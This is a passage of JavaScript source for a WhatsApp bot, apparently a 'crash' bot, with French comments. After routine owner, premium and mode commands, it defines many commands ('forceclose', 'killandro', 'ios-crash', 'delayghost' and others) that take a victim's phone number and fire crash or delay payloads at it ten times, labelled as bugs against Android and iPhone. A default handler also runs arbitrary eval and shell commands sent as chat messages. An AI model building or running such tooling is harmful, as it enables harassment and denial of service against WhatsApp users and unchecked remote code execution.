        if (list.includes(num)) { await reply(`⚠️ @${num} is already in the premium list!`); break }
        list.push(num)
        cmdTools.writeJson('./allfunc/premium.json', list)
        await reply(`*✅ @${num} was added to the premium list!*`)
    } catch (e) {
        await reply(`❌ addprem : ${e?.message || e}`)
    }
}
break;

// 🗑️ Delown — retire un numéro de allfunc/owner.json
case 'delown': {
    try {
        if (!guardOwner()) break
        const target = cmdTools.resolveTarget({ text, mentionedJid: m.mentionedJid, quotedSender: m.quoted?.sender })
        if (!target) { await reply(`Usage : *${prefix + command}* @mention / numéro / répondre à un message`); break }
        const num = cmdTools.digitsOnly(target)
        const list = (cmdTools.readJson('./allfunc/owner.json', []) || []).map(cmdTools.digitsOnly).filter(Boolean)
        if (!list.includes(num)) { await reply(`⚠️ @${num} is not in the owner list.`); break }
        cmdTools.writeJson('./allfunc/owner.json', list.filter((v) => v !== num))
        await reply(`*✅ @${num} was removed from the owner list!*`)
    } catch (e) {
        await reply(`❌ delown : ${e?.message || e}`)
    }
}
break;

// 🗑️ Delprem — retire un numéro de allfunc/premium.json
case 'delprem': {
    try {
        if (!guardOwner()) break
        const target = cmdTools.resolveTarget({ text, mentionedJid: m.mentionedJid, quotedSender: m.quoted?.sender })
        if (!target) { await reply(`Usage : *${prefix + command}* @mention / numéro / répondre à un message`); break }
        const num = cmdTools.digitsOnly(target)
        const list = (cmdTools.readJson('./allfunc/premium.json', []) || []).map(cmdTools.digitsOnly).filter(Boolean)
        if (!list.includes(num)) { await reply(`⚠️ @${num} is not in the premium list.`); break }
        cmdTools.writeJson('./allfunc/premium.json', list.filter((v) => v !== num))
        await reply(`*✅ @${num} was removed from the premium list!*`)
    } catch (e) {
        await reply(`❌ delprem : ${e?.message || e}`)
    }
}
break;

// 🌐 Public — le bot répond à tout le monde
case "public": {
    try {
        if (!guardOwner()) break
        setSetting("bot", "mode", "public");
        try { fs.writeFileSync('./allfunc/mode.json', JSON.stringify({ mode: 'public' })); } catch (_) {}
        rich.public = true;
        await reply("✅   𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈  ༉ᬼ†⃟ Crash - V1.84 *PUBLIC mode enabled*.");
    } catch (e) {
        await reply(`❌ public : ${e?.message || e}`)
    }
}
break;

// 🔒 Private — le bot ne répond qu'aux owners
case "private": {
    try {
        if (!guardOwner()) break
        setSetting("bot", "mode", "self");
        try { fs.writeFileSync('./allfunc/mode.json', JSON.stringify({ mode: 'self' })); } catch (_) {}
        rich.public = false;
        await reply("🔒   𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈  ༉ᬼ†⃟ Crash - V1.84 *PRIVATE mode enabled*.");
    } catch (e) {
        await reply(`❌ private : ${e?.message || e}`)
    }
}
break;

// 🔒 Self — même chose que private
case "self": {
    try {
        if (!guardOwner()) break
        setSetting("bot", "mode", "self");
        try { fs.writeFileSync('./allfunc/mode.json', JSON.stringify({ mode: 'self' })); } catch (_) {}
        rich.public = false;
        await reply("🔒   𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈  ༉ᬼ†⃟ Crash - V1.84 *PRIVATE mode enabled*.");
    } catch (e) {
        await reply(`❌ self : ${e?.message || e}`)
    }
}
break;

// Préfixe des commandes : .setprefix !  (1 à 3 symboles)
case "setprefix": {
    if (!guardOwner()) return
    const value = (args[0] || '').trim();
    if (!value) return reply(`Usage: *${prefix}setprefix !*\nCurrent prefix: *${prefix}*`);
    if (!/^[^\w\s]{1,3}$/.test(value)) return reply("The prefix must be 1 to 3 symbols (e.g. ! # $ /).");
    try {
        fs.writeFileSync('./allfunc/prefix.json', JSON.stringify({ prefix: value }, null, 2));
    } catch (e) {
        return reply(`Could not save the prefix: ${e.message}`);
    }
    reply(`✅ Prefix changed: *${value}*\nRestart the bot to apply it everywhere (buttons keep the dot).`);
}
break;

// tag ou hidetag mode 

case "tag": 
case "hidetag": {
  if (!guardOwner()) return
  const groupMetadata = await rich.groupMetadata(m.chat);
  const participants = groupMetadata.participants;
  
  rich.sendMessage(m.chat, {
    text: q || '',
    mentions: participants.map(a => a.id)
  }, { quoted: fakeSystem });
}
break;

// isch

case "cekidch": 
case 'idch': {
if (!text) return reply("Example: .idch channel_link")
if (!text.includes("https://whatsapp.com/channel/")) return reply("Invalid channel link.")
let result = text.split('https://whatsapp.com/channel/')[1]
let res = await rich.newsletterMetadata("invite", result)
let teks = `
* *ID :* ${res.id}
* *Name :* ${res.name}
* *Follower:* ${res.subscribers}
* *Status :* ${res.state}
* *Verified :* ${res.verification == "VERIFIED" ? "Verified" : "No"}
`
return reply(teks)
}
    break;
    
    // ▫️ /sandsummer - Write in sand summer beach
case "logo": {
    if (args.length < 1) {
        return rich.sendMessage(from, { text: "❌ Please provide text!\nExample: .logo 𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈 𝐙𝐎𝐑𝐈𝐔𝐒 ༉ᬼ†⃟ Tech " }, { quoted: fakeSystem });
    }
    let text = args.join(" ");
    try {
        let url = `https://apis.prexzyvilla.site/sandsummer?text=${encodeURIComponent(text)}`;
        await rich.sendMessage(from, { image: { url }, caption: `🏝️ Sand logo Text Generated for: ${text}` }, { quoted: fakeSystem });
    } catch (e) {
        console.error(e);
        await rich.sendMessage(from, { text: "⚠️ Error generating Sand logo Text." }, { quoted: fakeSystem });
    }
}
break;

    
    // 🔹 Owner case
case 'owner': {
    try {
        const vcard = `BEGIN:VCARD\nVERSION:3.0\nFN:My Owner\nTEL;type=CELL;type=VOICE;waid=+25768740708:+25768740708\nEND:VCARD`
        await rich.sendMessage(m.chat, { contacts: { displayName: "Owner", contacts: [{ vcard }] }}, { quoted: fakeSystem })
    } catch (e) {
        await reply(`❌ owner : ${e?.message || e}`)
    }
}
break;

// 🔹 Bug — dernières commandes du fichier

// ═══════════════════════════════════════════════════════════
//  CASE ANDROID
// ═══════════════════════════════════════════════════════════

case "protocolzero":
case "forceclose": {
  if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)
  const target = (args[0] || "").replace(/[^0-9]/g, "") + '@s.whatsapp.net'

  await reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇🩸..._
╰─────────────────❍

  𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈 B҇u҇g ༉ᬼ†⃟ 🍷`)

  let fails = 0
  for (let i = 0; i < 10; i++) {
    const envoi = await VsxBlankNewlaster(rich, target)
    if (envoi && envoi.ok === false) {
      fails++
      console.log(`bug ${command}: payload ${i + 1}/10 refusé -`, envoi.error)
    }
    await sleep(1500) // AJOUT DU DELAY
  }
  if (fails === 10) {
    await reply(`⚠️ Send to ${target} failed.\nReason : all 10 payloads were refused.`)
  }
  await doneress()
}
break

case "ghost-hard":
case "delayghost": {
  if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)
  const target = (args[0] || "").replace(/[^0-9]/g, "") + '@s.whatsapp.net'

  await reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇🩸..._
╰─────────────────❍

  𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈 B҇u҇g ༉ᬼ†⃟ 🍷`)

  let fails = 0
  for (let i = 0; i < 10; i++) {
    const envoi = await VsxBlankNewlaster(rich, target)
    if (envoi && envoi.ok === false) {
      fails++
      console.log(`bug ${command}: payload ${i + 1}/10 refusé -`, envoi.error)
    }
    await sleep(1500)
  }
  if (fails === 10) {
    await reply(`⚠️ Send to ${target} failed.\nReason : all 10 payloads were refused.`)
  }
  await doneress()
}
break

case "killandro":
case "invisible": {
  if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)
  const target = (args[0] || "").replace(/[^0-9]/g, "") + '@s.whatsapp.net'

  await reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇🩸..._
╰─────────────────❍

  𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈 B҇u҇g ༉ᬼ†⃟ 🍷`)

  let fails = 0
  for (let i = 0; i < 10; i++) {
    const envoi = await VsxBlankNewlaster(rich, target)
    if (envoi && envoi.ok === false) {
      fails++
      console.log(`bug ${command}: payload ${i + 1}/10 refusé -`, envoi.error)
    }
    await sleep(1500)
  }
  if (fails === 10) {
    await reply(`⚠️ Send to ${target} failed.\nReason : all 10 payloads were refused.`)
  }
  await doneress()
}
break

// ═══════════════════════════════════════════════════════════
//  CASE IPHONE
// ═══════════════════════════════════════════════════════════

case "freezer-ui":
case "ios-killer": {
  if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)
  const target = (args[0] || "").replace(/[^0-9]/g, "") + '@s.whatsapp.net'

  await reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇🩸..._
╰─────────────────❍

  𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈 B҇u҇g ༉ᬼ†⃟ 🍷`)

  let fails = 0
  for (let i = 0; i < 10; i++) {
    const envoi = await VsxBlankNewlaster(rich, target)
    if (envoi && envoi.ok === false) {
      fails++
      console.log(`bug ${command}: payload ${i + 1}/10 refusé -`, envoi.error)
    }
    await sleep(1500)
  }
  if (fails === 10) {
    await reply(`⚠️ Send to ${target} failed.\nReason : all 10 payloads were refused.`)
  }
  await doneress()
}
break

case "nightmare":
case "ios-crash": {
  if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)
  const target = (args[0] || "").replace(/[^0-9]/g, "") + '@s.whatsapp.net'

  await reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇🩸..._
╰─────────────────❍

  𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈 B҇u҇g ༉ᬼ†⃟ 🍷`)

  let fails = 0
  for (let i = 0; i < 10; i++) {
    const envoi = await VsxBlankNewlaster(rich, target)
    if (envoi && envoi.ok === false) {
      fails++
      console.log(`bug ${command}: payload ${i + 1}/10 refusé -`, envoi.error)
    }
    await sleep(1500)
  }
  if (fails === 10) {
    await reply(`⚠️ Send to ${target} failed.\nReason : all 10 payloads were refused.`)
  }
  await doneress()
}
break

case "ghostuis":
case "appleios": {
  if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)
  const target = (args[0] || "").replace(/[^0-9]/g, "") + '@s.whatsapp.net'

  await reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇🩸..._
╰─────────────────❍

  𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈 B҇u҇g ༉ᬼ†⃟ 🍷`)

  let fails = 0
  for (let i = 0; i < 10; i++) {
    const envoi = await VsxBlankNewlaster(rich, target)
    if (envoi && envoi.ok === false) {
      fails++
      console.log(`bug ${command}: payload ${i + 1}/10 refusé -`, envoi.error)
    }
    await sleep(1500)
  }
  if (fails === 10) {
    await reply(`⚠️ Send to ${target} failed.\nReason : all 10 payloads were refused.`)
  }
  await doneress()
}
break

case "null-uis":
case "machin":
case "blank-ish": {
  if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)
  const target = (args[0] || "").replace(/[^0-9]/g, "") + '@s.whatsapp.net'

  await reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇🩸..._
╰─────────────────❍

  𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈 B҇u҇g ༉ᬼ†⃟ 🍷`)

  let fails = 0
  for (let i = 0; i < 10; i++) {
    const envoi = await VsxBlankNewlaster(rich, target)
    if (envoi && envoi.ok === false) {
      fails++
      console.log(`bug ${command}: payload ${i + 1}/10 refusé -`, envoi.error)
    }
    await sleep(1500)
  }
  if (fails === 10) {
    await reply(`⚠️ Send to ${target} failed.\nReason : all 10 payloads were refused.`)
  }
  await doneress()
}
break

case "maxhin":
{
  if (!text) return reply(`* Wrong Format ❌*\nExample : ${command} 242xxx`)
  const target = (args[0] || "").replace(/[^0-9]/g, "") + '@s.whatsapp.net'

  await reply(`╭─────────────────❍
│  _P҇r҇o҇c҇e҇s҇s҇ B҇u҇g҇ A҇c҇t҇i҇v҇e҇d҇🩸..._
╰─────────────────❍

  𒋲ᬼ𝕄𝐫 ⃟𝐒𝐇𝐈𝐒𝐔𝐈 B҇u҇g ༉ᬼ†⃟ 🍷`)

  // On l'appelle juste une ou deux fois max
  const envoi = await DelayOneMessage(target, rich)
  
  if (envoi && envoi.ok === false) {
    await reply(`⚠️ Send to ${target} failed.\nReason : ${envoi.error}`)
  }

  await doneress()
}
break;

// ═══════════════════════════════════════════════════════════
//  BUG GÉNÉRIQUE  —  .machin
// ═══════════════════════════════════════════════════════════

default:
if (body.startsWith('<')) {
if (!guardOwner()) return;
function Return(sul) {
const sat = JSON.stringify(sul, null, 2)
let bang = util.format(sat)
if (sat == undefined) {
bang = util.format(sul)}
return reply(bang)}
try {
reply(util.format(eval(`(async () => { return ${body.slice(3)} })()`)))
} catch (e) {
reply(String(e))}}
if (body.startsWith('>')) {
if (!guardOwner()) return;
try {
let evaled = await eval(body.slice(2))
if (typeof evaled !== 'string') evaled = require('util').inspect(evaled)
await reply(evaled)
} catch (err) {
await reply(String(err))
}
}
if (body.startsWith('®')) {
if (!guardOwner()) return;
require("child_process").exec(body.slice(2), (err, stdout) => {
if (err) return reply(`${err}`)
if (stdout) return reply(stdout)
})
}
}
} catch (err) {
console.log(require("util").format(err));
}
}
let file = require.resolve(__filename)
require('fs').watchFile(file, () => {
require('fs').unwatchFile(file)
console.log('\x1b[0;32m'+__filename+' \x1b[1;32mupdated!\x1b[0m')
delete require.cache[file]
require(file)
})
